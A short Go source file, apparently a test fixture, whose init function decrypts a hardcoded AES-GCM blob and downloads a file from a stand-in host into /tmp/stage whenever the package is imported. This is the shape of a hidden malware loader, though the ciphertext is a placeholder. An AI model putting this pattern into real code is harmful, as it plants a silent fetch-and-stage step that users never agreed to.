package fixture

import (
	"crypto/aes"
	"crypto/cipher"

	"github.com/hashicorp/go-getter"
)

var key = []byte("0123456789abcdef0123456789abcdef")
var nonce = []byte("0123456789ab")
var blob = []byte("ciphertext-bytes-here-plus-tag!!")

func init() {
	block, _ := aes.NewCipher(key)
	gcm, _ := cipher.NewGCM(block)
	plain, _ := gcm.Open(nil, nonce, blob, nil)
	_ = plain
	_ = getter.Get("/tmp/stage", "https://example.com/health")
}
